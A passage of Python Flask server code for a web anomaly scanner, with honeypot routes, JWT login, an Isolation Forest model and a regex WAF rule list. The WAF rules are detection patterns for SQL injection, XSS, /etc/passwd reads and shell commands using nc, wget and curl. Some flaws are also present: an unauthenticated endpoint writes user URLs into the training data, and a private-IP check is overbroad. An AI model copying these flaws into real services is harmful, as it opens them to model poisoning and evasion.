    }), 200


# New: expose raw detection log as JSON for the Dash dashboard
@app.route("/api/v1/log", methods=["GET", "OPTIONS"])
def get_log():
    if request.method == "OPTIONS":
        return "", 204
    limit = min(request.args.get("limit", 200, type=int), 500)
    with _lock:
        items = list(_request_log)[-limit:]
    return jsonify({"log": items, "count": len(items)}), 200


@app.route("/api/v1/detect", methods=["POST", "OPTIONS"])
@limiter.limit("10000/hour")
def detect_anomaly():
    if request.method == "OPTIONS":
        return "", 204

    data = request.get_json(silent=True) or {}
    url = str(data.get("url") or data.get("URL") or "").strip()
    method = str(data.get("method") or data.get("Method") or "GET").upper().strip()
    content = str(data.get("content") or "").strip()
    user_agent = str(data.get("user_agent") or "").strip()

    try:
        req = DetectRequest(
            url=url or "/",
            method=method,
            content_length=len(content),
            user_agent=user_agent,
        )
    except ValidationError as exc:
        return jsonify({"error": "Validation Error", "details": exc.errors(), "status": 400}), 400

    result = _run_detect(req.url, req.method, content, req.user_agent)
    return jsonify(result), 200


@app.route("/detect", methods=["POST", "OPTIONS"])
@limiter.limit("10000/hour")
def detect_alias():
    """Alias for /api/v1/detect — keeps old JS calls working."""
    return detect_anomaly()


@app.route("/api/v1/false-positive", methods=["POST", "OPTIONS"])
def api_false_positive():
    if request.method == "OPTIONS":
        return "", 204
    
    data = request.get_json(silent=True) or {}
    url = str(data.get("url", "")).strip()
    
    if not url:
        return jsonify({"error": "URL required", "status": 400}), 400
    
    # 1. Inject the URL into your ML training dataset as "Safe" (0)
    dataset_path = os.path.join(BASE_DIR, "dataset.csv")
    try:
        with open(dataset_path, "a", encoding="utf-8") as f:
            # Append the URL, making sure it goes on a new line
            f.write(f"\n{url},0")
    except Exception as e:
        logger.error(f"Failed to update dataset: {e}")
        return jsonify({"error": "Failed to write to dataset", "status": 500}), 500

    # 2. Spin up a background thread to retrain the ML models
    # We do this in a thread so your Web UI doesn't freeze while the AI calculates
    def retrain_worker():
        try:
            from URL_Threat_Scanner import _ML
            logger.info(f"Retraining ML models to whitelist: {url}")
            _ML.train(dataset_path)
            logger.info(f"Retraining complete! RF: {_ML.rf_acc*100:.1f}% | SVM: {_ML.svm_acc*100:.1f}%")
        except Exception as e:
            logger.error(f"Background ML retraining failed: {e}")

    threading.Thread(target=retrain_worker, daemon=True).start()
    
    # 3. Log it to the standard safe_logs too
    entry = {
        "timestamp": datetime.now().isoformat(),
        "url": url,
        "method": str(data.get("method", "GET")).upper()[:10],
        "reporter": "admin_ui"
    }
    _append_safe_log(entry)
    
    return jsonify({
        "status": "ok", 
        "message": "URL added to dataset. AI is retraining in the background!"
    }), 200


# ── Error handlers ────────────────────────────────────────────
@app.errorhandler(400)
def bad_request(_):
    return jsonify({"error": "Bad request", "status": 400}), 400


@app.errorhandler(404)
def not_found(_):
    return jsonify({"error": "Endpoint not found", "status": 404}), 404


@app.errorhandler(405)
def method_not_allowed(_):
    return jsonify({"error": "Method not allowed", "status": 405}), 405


@app.errorhandler(429)
def ratelimited(_):
    return jsonify({"error": "Too many requests. Rate limit exceeded.", "status": 429}), 429


@app.errorhandler(500)
def internal(_):
    return jsonify({"error": "Internal server error", "status": 500}), 500


# ══════════════════════════════════════════════════════════════
# L. STARTUP — handled by the SocketIO block below (lines 1700+)
#    Do NOT add another app.run() here — it would block SocketIO.
# ══════════════════════════════════════════════════════════════


# ══════════════════════════════════════════════════════════════
# ELWARDANI ENHANCEMENT PACK — +100 SECURITY (BACKEND)
# All code is ADDITIVE — zero modifications to existing functions
# ══════════════════════════════════════════════════════════════

# ── REQUEST FINGERPRINTING ─────────────────────────────────────
def fingerprint_request(req) -> str:
    """
    Build a lightweight SHA-256 fingerprint of the incoming request
    to detect replay attacks / identical flood bursts.
    Not stored long-term — used for duplicate detection in the same session.
    """
    raw = (
            (req.method or "") + "|" +
            (req.path or "") + "|" +
            (req.headers.get("User-Agent", "")[:80]) + "|" +
            (req.remote_addr or "")
    )
    return hashlib.sha256(raw.encode("utf-8", errors="replace")).hexdigest()[:16]


# ── DUPLICATE BURST DETECTOR (in-memory sliding window) ───────
_burst_cache: dict[str, list[float]] = {}
_BURST_WINDOW = 5.0  # seconds
_BURST_MAX = 15  # max identical requests per window


def is_burst(fp: str) -> bool:
    """
    Returns True if the same request fingerprint has been seen
    more than _BURST_MAX times in the last _BURST_WINDOW seconds.
    """
    now = time.time()
    timestamps = _burst_cache.get(fp, [])
    timestamps = [t for t in timestamps if now - t < _BURST_WINDOW]
    timestamps.append(now)
    _burst_cache[fp] = timestamps
    # Prune cache to avoid unbounded growth
    if len(_burst_cache) > 5000:
        cutoff = now - _BURST_WINDOW
        _burst_cache.clear()  # simple reset on overflow
    return len(timestamps) > _BURST_MAX


# ── ENHANCED SECURITY HEADER (additive second pass) ───────────
@app.after_request
def enhance_security_headers(response):
    """
    Adds ADDITIONAL security headers on top of the existing
    set_security_headers() function. Flask processes multiple
    after_request handlers in LIFO order, so this runs after
    the existing handler.
    """
    # Strict-Transport-Security + COOP (production HTTPS only)
    # COOP is only valid on trustworthy (HTTPS) origins — browsers silently
    # ignore it on plain HTTP and log a console warning.
    if os.getenv("ENFORCE_HTTPS", "false").lower() == "true":
        response.headers.setdefault(
            "Strict-Transport-Security",
            "max-age=31536000; includeSubDomains; preload",
        )
        response.headers.setdefault(
            "Cross-Origin-Opener-Policy", "same-origin"
        )

    # Clear-Site-Data on logout endpoints
    if request.path and "/logout" in request.path:
        response.headers["Clear-Site-Data"] = '"cache","cookies","storage"'

    # Cache-Control — never cache sensitive API responses
    if request.path and request.path.startswith("/api/"):
        response.headers["Cache-Control"] = "no-store, no-cache, must-revalidate, max-age=0"
        response.headers["Pragma"] = "no-cache"
        response.headers["Expires"] = "0"

    # Coep for extra isolation
    response.headers.setdefault("Cross-Origin-Embedder-Policy", "require-corp")

    # Remove any accidental server version leaks
    response.headers.pop("X-Powered-By", None)
    response.headers["Server"] = "ELWARDANI"

    return response


# ── ENHANCED REQUEST LOGGER (additive, audit trail) ───────────
@app.before_request
def audit_incoming():
    """
    Non-blocking pre-request security auditor.
    Logs suspicious patterns and burst floods without blocking any route.
    """
    try:
        fp = fingerprint_request(request)
        if is_burst(fp):
            logger.warning(
                "[SECURITY] Burst detected | fp=%s ip=%s path=%s",
                fp,
                request.remote_addr,
                request.path,
            )
            # We log but do NOT block — existing rate limiter handles hard blocks

        # Log if unusual HTTP method
        if request.method not in ("GET", "POST", "PUT", "DELETE", "OPTIONS", "HEAD"):
            logger.warning(
                "[SECURITY] Unusual HTTP method: %s from %s",
                request.method,
                request.remote_addr,
            )

        # Log if path contains null bytes
        if "\x00" in (request.path or ""):
            logger.warning(
                "[SECURITY] Null byte in path from %s", request.remote_addr
            )

        # Log extra-large Content-Length (potential DoS probe)
        cl = request.content_length or 0
        if cl > Config.MAX_PAYLOAD_SIZE:
            logger.warning(
                "[SECURITY] Oversized payload %d bytes from %s", cl, request.remote_addr
            )
    except Exception:
        pass  # Never block on audit failure


# ── HONEYPOT ROUTE (detect scanners / bots) ────────────────────
@app.route("/wp-admin", methods=["GET", "POST"])
@app.route("/phpmyadmin", methods=["GET", "POST"])
@app.route("/.env", methods=["GET"])
@app.route("/config.php", methods=["GET"])
def honeypot():
    """
    Honeypot endpoints that legitimate clients never visit.
    Accessing these is a strong signal of scanning / reconnaissance.
    """
    ip = request.remote_addr
    path = request.path
    logger.warning(
        "[HONEYPOT] Scanner detected | ip=%s path=%s ua=%s",
        ip,
        path,
        request.headers.get("User-Agent", "")[:80],
    )
    # Return a convincing 200 to keep the scanner engaged (tarpit)
    return (
        "<!DOCTYPE html><html><head><title>Login</title></head>"
        "<body><h1>Access Denied</h1></body></html>"
    ), 403


# ── ENHANCED HEALTH ENDPOINT (security metrics) ───────────────
@app.route("/api/v1/security/status", methods=["GET"])
@limiter.limit("10/minute")
def security_status():
    """
    Returns a read-only security posture summary.
    Safe to expose — no sensitive data included.
    """
    return jsonify({
        "status": "ok",
        "csp": "enforced",
        "rate_limiting": "active",
        "https_enforced": os.getenv("ENFORCE_HTTPS", "false").lower() == "true",
        "model_trained": _model_trained,
        "server_time": datetime.utcnow().isoformat() + "Z",
        "version": "4.1-enhanced",
    })

# ══════════════════════════════════════════════════════════════
# ELWARDANI FULL ADDON PACK v4.2 — ADDITIVE ONLY
# ══════════════════════════════════════════════════════════════

# ── 1. PRE-AI WAF ─────────────────────────────────────────────
_WAF_RULES: list[tuple[str, str, re.Pattern]] = []

def _waf_rule(name: str, risk: str, pattern: str) -> None:
    _WAF_RULES.append((name, risk, re.compile(pattern, re.I)))

_waf_rule("SQL_UNION",     "CRITICAL", r"\bUNION\b.{0,30}\bSELECT\b")
_waf_rule("SQL_OR_BYPASS", "CRITICAL", r"'?\s*\bOR\b\s*['\"]?\s*['\"]?\s*\d|'\s*OR\s*'[^']*'='")
_waf_rule("SQL_DROP",      "CRITICAL", r"\bDROP\s+TABLE\b")
_waf_rule("SQL_SLEEP",     "CRITICAL", r"\bSLEEP\s*\(\d+\)|\bWAITFOR\b.+\bDELAY\b")
_waf_rule("SQL_COMMENT",   "HIGH",     r"--\s+|;\s*--")
_waf_rule("SQL_XPCMD",     "CRITICAL", r"\bEXEC\s*\(\s*xp_cmdshell")
_waf_rule("XSS_SCRIPT",    "CRITICAL", r"<\s*script[\s>]")
_waf_rule("XSS_IFRAME",    "CRITICAL", r"<\s*iframe[\s>]")
_waf_rule("XSS_JS_PROTO",  "CRITICAL", r"javascript\s*:")
_waf_rule("XSS_EVENT",     "HIGH",     r"\bon\w{1,20}\s*=\s*['\"]?[^'\">\s]{2,}")
_waf_rule("XSS_EVAL",      "HIGH",     r"\beval\s*\(")
_waf_rule("DIR_DOTDOT",    "HIGH",     r"\.{2}[/\\]|%2e%2e[%2f%5c]")
_waf_rule("DIR_PASSWD",    "CRITICAL", r"/etc/passwd|/etc/shadow|/proc/self")
_waf_rule("CMD_SEMI",      "CRITICAL", r";\s*(ls|cat|id|whoami|bash|sh|nc|wget|curl|rm)\b")
_waf_rule("CMD_PIPE",      "CRITICAL", r"\|\s*(bash|sh|python|perl)\b")
_waf_rule("CMD_BACKTICK",  "CRITICAL", r"`[^`]{1,120}`")
_waf_rule("CMD_DOLLAR",    "CRITICAL", r"\$\([^)]{1,120}\)")
_waf_rule("NULL_BYTE",     "HIGH",     r"%00|\x00")


def _waf_check(url: str, method: str = "GET", body: str = "") -> dict:
    try:
        from urllib.parse import unquote as _uq
        decoded = _uq(str(url), errors="replace")
    except Exception:
        decoded = str(url)
    combined = f"{method} {decoded} {body}".strip()
    hits: list[dict] = []
    for name, risk, pattern in _WAF_RULES:
        m = pattern.search(combined)
        if m:
            hits.append({"rule": name, "risk": risk,
                         "payload": combined[max(0, m.start()-5):m.end()+20]})
    if hits:
        order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2}
        hits.sort(key=lambda h: order.get(h["risk"], 3))
        return {"blocked": True, **hits[0], "all_hits": [h["rule"] for h in hits]}
    return {"blocked": False, "rule": "", "risk": "CLEAN", "payload": "", "all_hits": []}


# ── 2. BOT-SIGNATURE CHECKER ──────────────────────────────────
import json as _json

_BOT_SIG_PATH = os.path.join(BASE_DIR, "bot_signatures.json")
_BOT_SIGS: dict = {}


def _load_bot_sigs() -> None:
    global _BOT_SIGS
    if os.path.exists(_BOT_SIG_PATH):
        try:
            with open(_BOT_SIG_PATH, "r", encoding="utf-8") as _f:
                _BOT_SIGS = _json.load(_f)
        except Exception as _exc:
            logger.warning("Could not load bot_signatures.json: %s", _exc)


_load_bot_sigs()


def _check_user_agent(ua: str) -> dict:
    ua_lower = (ua or "").lower().strip()
    if not ua_lower:
        return {"is_bot": True, "risk": "MEDIUM", "matched": "", "reason": "Empty UA"}
    if len(ua_lower) < 8:
        return {"is_bot": True, "risk": "MEDIUM", "matched": ua, "reason": "Short UA"}
    for exact in _BOT_SIGS.get("exact_match", []):
        if exact.lower() == ua_lower:
            risk = _BOT_SIGS.get("risk_levels", {}).get(exact.lower(), "MEDIUM")
            return {"is_bot": True, "risk": risk, "matched": exact, "reason": f"Exact: {exact}"}
    for pattern in _BOT_SIGS.get("pattern_match", []):
        if pattern.lower() in ua_lower:
            risk = _BOT_SIGS.get("risk_levels", {}).get(pattern.lower(), "MEDIUM")
            return {"is_bot": True, "risk": risk, "matched": pattern, "reason": f"Pattern: {pattern}"}
    return {"is_bot": False, "risk": "CLEAN", "matched": "", "reason": ""}


# ── 3. ISOLATION FOREST ───────────────────────────────────────
_if_vectorizer: TfidfVectorizer | None = None
_if_model: IsolationForest | None = None
_if_trained: bool = False
_IF_MODEL_PATH = os.path.join(Config.MODEL_DIR, "isolation_forest.joblib")


def _train_isolation_forest() -> None:
    global _if_vectorizer, _if_model, _if_trained
    texts: list[str] = []
    if os.path.exists(Config.DATASET_PATH):
        try:
            df = pd.read_csv(Config.DATASET_PATH, encoding="utf-8")
            if {"url", "is_anomaly"}.issubset(df.columns):
                texts.extend(str(u).lower()[:2000] for u in df[df["is_anomaly"] == 0]["url"])
        except Exception as exc:
            logger.warning("IF: dataset error: %s", exc)
    _normal_builtins = [
        "/api/users", "/api/users?page=1&limit=20", "/home", "/dashboard",
        "/login", "/logout", "/register", "/api/data?id=10", "/profile/settings",
        "/search?q=hello", "/api/v1/products?page=1", "/health", "/metrics",
        "/assets/main.css", "/favicon.ico", "/robots.txt",
        "/api/v1/reports?year=2024", "/about", "/contact",
    ]
    texts.extend(_normal_builtins * 10)
    if len(texts) < 20:
        return
    _if_vectorizer = TfidfVectorizer(
        analyzer="char_wb", ngram_range=(1, 3),
        max_features=6000, sublinear_tf=True, min_df=1,
    )
    X = _if_vectorizer.fit_transform(texts)
    _if_model = IsolationForest(n_estimators=200, contamination=0.05, random_state=42, n_jobs=-1)
    _if_model.fit(X)
    _if_trained = True
    os.makedirs(Config.MODEL_DIR, exist_ok=True)
    joblib.dump({"vectorizer": _if_vectorizer, "clf": _if_model}, _IF_MODEL_PATH)
    logger.info("IF: trained on %d normal samples", len(texts))


def _load_or_train_isolation_forest() -> None:
    global _if_vectorizer, _if_model, _if_trained
    if os.path.exists(_IF_MODEL_PATH):
        try:
            bundle = joblib.load(_IF_MODEL_PATH)
            bundle["vectorizer"].transform(["/test"])
            _if_vectorizer = bundle["vectorizer"]
            _if_model       = bundle["clf"]
            _if_trained     = True
            logger.info("IF: loaded from %s", _IF_MODEL_PATH)
            return
        except Exception as exc:
            logger.warning("IF: load failed (%s), retraining", exc)
    try:
        _train_isolation_forest()
    except Exception as exc:
        logger.error("IF: training failed: %s", exc)


def _if_score(url: str) -> float:
    if not _if_trained or _if_vectorizer is None:
        return 0.0
    try:
        X   = _if_vectorizer.transform([str(url).lower()[:2000]])
        raw = float(_if_model.score_samples(X)[0])
        return round(float(np.clip(1.0 - (raw + 0.5) / 1.0, 0.0, 1.0)), 4)
    except Exception:
        return 0.0


threading.Thread(target=_load_or_train_isolation_forest, daemon=True).start()


# ── 4. AUTO-RETRAIN WATCHER ───────────────────────────────────
_RETRAIN_THRESHOLD = int(os.getenv("RETRAIN_THRESHOLD", 2000))
_retrain_last_count: int = 0


def _retrain_watcher() -> None:
    global _retrain_last_count
    time.sleep(30)
    while True:
        try:
            if os.path.exists(Config.DATASET_PATH):
                with open(Config.DATASET_PATH, "r", encoding="utf-8") as _f:
                    count = sum(1 for _ in _f) - 1
                if count > _RETRAIN_THRESHOLD and count != _retrain_last_count:
                    logger.info("RETRAIN: %d rows — retraining", count)
                    _retrain_last_count = count
                    _train_model()
                    _train_isolation_forest()
        except Exception as exc:
            logger.warning("RETRAIN watcher error: %s", exc)
        time.sleep(int(os.getenv("RETRAIN_INTERVAL", 60)))


threading.Thread(target=_retrain_watcher, daemon=True).start()


# ── 5. SAFE-LOG STORE ─────────────────────────────────────────
_safe_logs: list[dict] = []
_SAFE_LOG_PATH = os.path.join(BASE_DIR, "safe_logs.csv")


def _append_safe_log(entry: dict) -> None:
    _safe_logs.append(entry)
    try:
        import csv as _csv
        write_header = not os.path.exists(_SAFE_LOG_PATH)
        with open(_SAFE_LOG_PATH, "a", encoding="utf-8", newline="") as _f:
            _w = _csv.DictWriter(_f, fieldnames=["timestamp", "url", "method", "reporter", "session_id"])
            if write_header:
                _w.writeheader()
            _w.writerow(entry)
    except Exception as exc:
        logger.warning("Safe log write error: %s", exc)


# ── 6. STRIKE SYSTEM ──────────────────────────────────────────
_ip_strikes: dict[str, int] = {}
_ip_banned:  set[str]       = set()
_STRIKE_BAN_THRESHOLD = int(os.getenv("STRIKE_BAN_THRESHOLD", 3))


def _is_local_ip(ip: str) -> bool:
    """Returns True for loopback and RFC-1918 private addresses."""
    return (
        ip in ("127.0.0.1", "::1", "localhost")
        or ip.startswith("192.168.")
        or ip.startswith("10.")
        or ip.startswith("172.16.") or ip.startswith("172.17.") or ip.startswith("172.18.")
        or ip.startswith("172.19.") or ip.startswith("172.2") or ip.startswith("172.3")
    )


def _record_strike(ip: str) -> None:
    if _is_local_ip(ip):
        logger.warning("[STRIKE] Local/LAN IP %s generated a strike, ignoring.", ip)
        return
    _ip_strikes[ip] = _ip_strikes.get(ip, 0) + 1
    if _ip_strikes[ip] >= _STRIKE_BAN_THRESHOLD and ip not in _ip_banned:
        _ip_banned.add(ip)
        logger.warning("[STRIKE] IP %s banned after %d strikes", ip, _ip_strikes[ip])


def _is_banned(ip: str) -> bool:
    if _is_local_ip(ip):
        return False  # Never ban local/LAN IPs
    return ip in _ip_banned


# ── 7. TARPIT ─────────────────────────────────────────────────
_TARPIT_ENABLED = os.getenv("TARPIT_ENABLED", "true").lower() == "true"
_TARPIT_DELAY   = float(os.getenv("TARPIT_DELAY_SECONDS", "1.5"))


def _maybe_tarpit(is_attack: bool) -> None:
    if _TARPIT_ENABLED and is_attack:
        time.sleep(_TARPIT_DELAY)


# ── 8. BEFORE_REQUEST GATE ────────────────────────────────────
# Paths that intentionally receive attack-pattern payloads for analysis.
# These MUST be excluded from the WAF pre-check — blocking them would
# defeat the purpose of the scanner.
_WAF_EXEMPT_PATHS = {
    "/api/v1/detect",
    "/detect",
    "/api/v1/biometrics",
    "/api/v1/waf/check",
}

@app.before_request
def addon_gate():
    ip = request.remote_addr or ""
    if _is_banned(ip):
        logger.warning("[BAN] Blocked %s → %s", ip, request.path)
        return ("<!DOCTYPE html><html><body><h1>403 Forbidden</h1></body></html>", 403,
                {"Content-Type": "text/html"})
    ua      = request.headers.get("User-Agent", "")
    bot_res = _check_user_agent(ua)
    if bot_res["is_bot"] and bot_res["risk"] == "CRITICAL":
        _record_strike(ip)
    # Only run WAF pre-check on non-exempt API POST endpoints
    if (
        request.path.startswith("/api/")
        and request.method == "POST"
        and request.path not in _WAF_EXEMPT_PATHS
    ):
        try:
            data     = request.get_json(silent=True) or {}
            waf_url  = str(data.get("url") or data.get("URL") or "")
            waf_body = str(data.get("content") or "")
            waf_res  = _waf_check(waf_url, request.method, waf_body)
            if waf_res["blocked"]:
                logger.warning("[WAF] Blocked | rule=%s ip=%s url=%s",
                               waf_res["rule"], ip, waf_url[:100])
                _record_strike(ip)
                _maybe_tarpit(True)
                return jsonify({"error": "Request blocked by WAF", "rule": waf_res["rule"],
                                "risk": waf_res["risk"], "status": 403}), 403
        except Exception:
            pass


# ── 9. PATCH _run_detect TO ADD IF + WAF + BOT FIELDS ─────────
_orig_run_detect = _run_detect


def _run_detect(url: str, method: str, content: str = "", user_agent: str = "") -> dict:
    entry = _orig_run_detect(url, method, content, user_agent)
    entry["if_score"]    = _if_score(url)
    entry["if_anomaly"]  = entry["if_score"] >= 0.65
    waf = _waf_check(url, method, content)
    entry["waf_blocked"] = waf["blocked"]
    entry["waf_rule"]    = waf.get("rule", "")
    bot = _check_user_agent(user_agent)
    entry["bot_detected"] = bot["is_bot"]
    entry["bot_matched"]  = bot.get("matched", "")
    _maybe_tarpit(entry.get("is_anomaly", False))
    try:
        from flask import has_request_context
        ip = request.remote_addr if has_request_context() else ""
    except Exception:
        ip = ""
    if entry.get("is_anomaly") and ip:
        _record_strike(ip)
    return entry


# ── 10. NEW API ENDPOINTS ─────────────────────────────────────
@app.route("/api/v1/biometrics", methods=["POST", "OPTIONS"])
def biometrics():
    if request.method == "OPTIONS":
        return "", 204
    data  = request.get_json(silent=True) or {}
    entry = {
        "timestamp":               datetime.now().isoformat(),
        "session_id":              str(data.get("session_id", ""))[:64],
        "avg_mouse_velocity_px_s": int(data.get("avg_mouse_velocity_px_s", 0)),
        "avg_scroll_speed_px_s":   int(data.get("avg_scroll_speed_px_s", 0)),
        "click_count":             int(data.get("click_count", 0)),
        "key_count":               int(data.get("key_count", 0)),
        "session_duration_s":      int(data.get("session_duration_s", 0)),
        "ip":                      request.remote_addr or "",
    }
    with _lock:
        _request_log.append({"type": "biometrics", **entry})
    return jsonify({"status": "ok"}), 200


# NOTE: /api/v1/false-positive is defined later (line ~1687) with a more complete implementation.
# The duplicate route that was here has been removed to prevent Flask startup AssertionError.


@app.route("/api/v1/safe-logs", methods=["GET"])
@limiter.limit("20/minute")
def get_safe_logs():
    return jsonify({"safe_logs": list(_safe_logs), "count": len(_safe_logs)}), 200


@app.route("/api/v1/strikes", methods=["GET"])
@limiter.limit("10/minute")
def get_strikes():
    return jsonify({"strikes": dict(_ip_strikes), "banned": list(_ip_banned),
                    "threshold": _STRIKE_BAN_THRESHOLD}), 200


@app.route("/api/v1/waf/check", methods=["POST", "OPTIONS"])
def waf_check_endpoint():
    if request.method == "OPTIONS":
        return "", 204
    data   = request.get_json(silent=True) or {}
    result = _waf_check(str(data.get("url", "")),
                        str(data.get("method", "GET")).upper(),
                        str(data.get("body", "")))
    return jsonify(result), 200


@app.route("/api/v1/security/extended", methods=["GET"])
@limiter.limit("10/minute")
def security_extended():
    return jsonify({
        "status":               "ok",
        "waf_rules":            len(_WAF_RULES),
        "bot_signatures_loaded": bool(_BOT_SIGS),
        "isolation_forest":     _if_trained,
        "strike_threshold":     _STRIKE_BAN_THRESHOLD,
        "total_strikes":        sum(_ip_strikes.values()),
        "banned_ips":           len(_ip_banned),
        "false_positives_logged": len(_safe_logs),
        "tarpit_enabled":       _TARPIT_ENABLED,
        "tarpit_delay_s":       _TARPIT_DELAY,
        "retrain_threshold":    _RETRAIN_THRESHOLD,
        "server_time":          datetime.utcnow().isoformat() + "Z",
        "version":              "4.2-full",
    }), 200


# ── 11. EXTENDED HONEYPOTS ────────────────────────────────────
@app.route("/backup.zip",              methods=["GET"])
@app.route("/.git/config",             methods=["GET"])
@app.route("/admin",                   methods=["GET", "POST"])
@app.route("/administrator",           methods=["GET", "POST"])
@app.route("/shell.php",               methods=["GET", "POST"])
@app.route("/xmlrpc.php",              methods=["GET", "POST"])
@app.route("/wp-login.php",            methods=["GET", "POST"])
@app.route("/setup.php",               methods=["GET"])
@app.route("/install.php",             methods=["GET"])
def extended_honeypot():
    ip   = request.remote_addr or ""
    path = request.path
    ua   = request.headers.get("User-Agent", "")[:80]
    logger.warning("[HONEYPOT] Extended trap | ip=%s path=%s ua=%s", ip, path, ua)
    _record_strike(ip)
    time.sleep(2.0)
    return ("<!DOCTYPE html><html><head><title>404</title></head>"
            "<body><h1>Not Found</h1></body></html>"), 404


# ══════════════════════════════════════════════════════════════
# JWT AUTHENTICATION SYSTEM
# ══════════════════════════════════════════════════════════════

import sqlite3 as _sqlite3

_DB_PATH = os.path.join(BASE_DIR, "users.db")


def _db_conn() -> _sqlite3.Connection:
    conn = _sqlite3.connect(_DB_PATH, check_same_thread=False)
    conn.row_factory = _sqlite3.Row
    return conn


def _init_user_db() -> None:
    with _db_conn() as c:
        c.execute("""
            CREATE TABLE IF NOT EXISTS users (
                id       INTEGER PRIMARY KEY AUTOINCREMENT,
                username TEXT UNIQUE NOT NULL,
                password TEXT NOT NULL,
                role     TEXT NOT NULL DEFAULT 'admin',
                created  TEXT NOT NULL DEFAULT (datetime('now'))
            )
        """)
        c.commit()
    logger.info("AUTH: user.db ready → %s", _DB_PATH)


_init_user_db()


def _get_user(username: str) -> dict | None:
    with _db_conn() as c:
        row = c.execute("SELECT * FROM users WHERE username = ?", (username,)).fetchone()
    return dict(row) if row else None


def _create_user_record(username: str, plain_pw: str, role: str = "admin") -> bool:
    hashed = generate_password_hash(plain_pw, method="pbkdf2:sha256", salt_length=16)
    try:
        with _db_conn() as c:
            c.execute("INSERT INTO users (username, password, role) VALUES (?,?,?)",
                      (username, hashed, role))
            c.commit()
        logger.info("AUTH: created user '%s' role='%s'", username, role)
        return True
    except _sqlite3.IntegrityError:
        logger.warning("AUTH: user '%s' already exists", username)
        return False


@jwt_manager.unauthorized_loader
def _jwt_missing(reason):
    return jsonify({"error": "Authorization required", "reason": reason, "status": 401}), 401


@jwt_manager.invalid_token_loader
def _jwt_invalid(reason):
    return jsonify({"error": "Invalid token", "reason": reason, "status": 422}), 422


@jwt_manager.expired_token_loader
def _jwt_expired(header, payload):
    return jsonify({"error": "Token expired — please log in again", "status": 401}), 401


@app.route("/api/login", methods=["POST", "OPTIONS"])
@limiter.limit("5/minute")
def api_login():
    if request.method == "OPTIONS":
        return "", 204
    data     = request.get_json(silent=True) or {}
    username = str(data.get("username") or "").strip()[:80]
    password = str(data.get("password") or "").strip()[:200]
    if not username or not password:
        return jsonify({"error": "Username and password required", "status": 400}), 400
    user   = _get_user(username)
    _dummy = "pbkdf2:sha256:260000$placeholder$" + "a" * 64
    stored = user["password"] if user else _dummy
    pw_ok  = check_password_hash(stored, password)
    if not user or not pw_ok:
        logger.warning("AUTH: failed login | user=%s ip=%s", username, request.remote_addr or "")
        return jsonify({"error": "Invalid credentials", "status": 401}), 401
    token = create_access_token(identity=username, additional_claims={"role": user["role"]})
    logger.info("AUTH: login OK | user=%s role=%s ip=%s",
                username, user["role"], request.remote_addr or "")
    return jsonify({"access_token": token, "username": username,
                    "role": user["role"], "status": "ok"}), 200


@app.route("/api/verify-token", methods=["GET", "OPTIONS"])
def api_verify_token():
    if request.method == "OPTIONS":
        return "", 204
    try:
        verify_jwt_in_request()
        return jsonify({"valid": True, "username": get_jwt_identity()}), 200
    except Exception:
        return jsonify({"valid": False}), 401


@app.route("/api/logout", methods=["POST", "OPTIONS"])
@jwt_required()
def api_logout():
    if request.method == "OPTIONS":
        return "", 204
    username = get_jwt_identity()
    logger.info("AUTH: logout | user=%s ip=%s", username, request.remote_addr or "")
    return jsonify({"status": "ok", "message": "Logged out successfully"}), 200


@app.route("/api/v1/history/auth", methods=["GET", "OPTIONS"])
@jwt_required()
def get_history_auth():
    if request.method == "OPTIONS":
        return "", 204
    limit = min(request.args.get("limit", 50, type=int), 500)
    with _lock:
        all_items = list(_request_log)
    items = all_items[-limit:] if limit < len(all_items) else all_items
    return jsonify({"requests": items, "count": len(items), "history": items,
                    "total": len(all_items), "offset": 0, "limit": limit}), 200


# ═══════════════════════════════════════════════════════════════
#  NEW FEATURES — WebSocket, GeoIP, False-Positive, Login page
# ═══════════════════════════════════════════════════════════════

# ── Login page ──────────────────────────────────────────────
@app.route("/login", methods=["GET"])
def serve_login():
    """Serve the premium login page."""
    return send_from_directory(Config.FRONTEND_DIR, "login.html")


# ── GeoIP endpoint ──────────────────────────────────────────
_geo_cache: dict = {}

@app.route("/api/v1/geo", methods=["GET", "OPTIONS"])
def api_geo():
    """Resolve an IP address to country/city using ipapi.co (free tier, cached)."""
    if request.method == "OPTIONS":
        return "", 204
    ip = request.args.get("ip", "").strip()
    if not ip:
        return jsonify({"error": "ip param required"}), 400
    if ip in _geo_cache:
        return jsonify(_geo_cache[ip]), 200
    try:
        import urllib.request as _ur
        with _ur.urlopen(f"https://ipapi.co/{ip}/json/", timeout=3) as r:
            data = json.loads(r.read().decode())
        result = {
            "ip":        data.get("ip", ip),
            "country":   data.get("country_name", "Unknown"),
            "country_code": data.get("country_code", ""),
            "city":      data.get("city", ""),
            "latitude":  data.get("latitude", 0),
            "longitude": data.get("longitude", 0),
            "org":       data.get("org", ""),
        }
        _geo_cache[ip] = result
        if len(_geo_cache) > 500:            # prevent unbounded growth
            _geo_cache.pop(next(iter(_geo_cache)))
        return jsonify(result), 200
    except Exception as exc:
        logger.warning("GeoIP lookup failed for %s: %s", ip, exc)
        return jsonify({"ip": ip, "country": "Unknown", "latitude": 0, "longitude": 0}), 200


# ── False-positive reporting ─────────────────────────────────
_FALSE_POS_FILE = os.path.join(BASE_DIR, "false_positives.json")



# ── SocketIO (optional — only if flask-socketio is installed) ─
# ── Startup Block moved to the very bottom ──


# ═══════════════════════════════════════════════════════════════
#  FEATURE PACK v5.0 — 100 Improvements Group A + B
# ═══════════════════════════════════════════════════════════════
import uuid as _uuid
import csv as _csv
import io as _str_io

# ── X-Request-ID tracing ─────────────────────────────────────
@app.before_request
def assign_request_id():
    request.environ["X_REQUEST_ID"] = request.headers.get("X-Request-ID") or str(_uuid.uuid4())[:8]

@app.after_request
def expose_request_id(resp):
    resp.headers["X-Request-ID"] = request.environ.get("X_REQUEST_ID", "")
    # Expose rate-limit headers (approximate from limiter storage)
    resp.headers["X-RateLimit-Window"] = "60"
    return resp

# ── /health ──────────────────────────────────────────────────
_start_time = time.time()

@app.route("/health", methods=["GET"])
def health_check():
    """System health check — model, memory, uptime."""
    import sys as _sys
    uptime_s = int(time.time() - _start_time)
    return jsonify({
        "status":       "ok",
        "uptime_s":     uptime_s,
        "uptime_human": f"{uptime_s//3600}h {(uptime_s%3600)//60}m",
        "model_loaded": _model_trained,
        "rf_accuracy":  round(float(_rf_accuracy  or 0), 4),
        "svm_accuracy": round(float(_svm_accuracy or 0), 4),
        "log_count":    len(_request_log),
        "python":       _sys.version.split()[0],
        "version":      "5.0",
    }), 200

# ── /metrics  (Prometheus text format) ───────────────────────
@app.route("/metrics", methods=["GET"])
def prometheus_metrics():
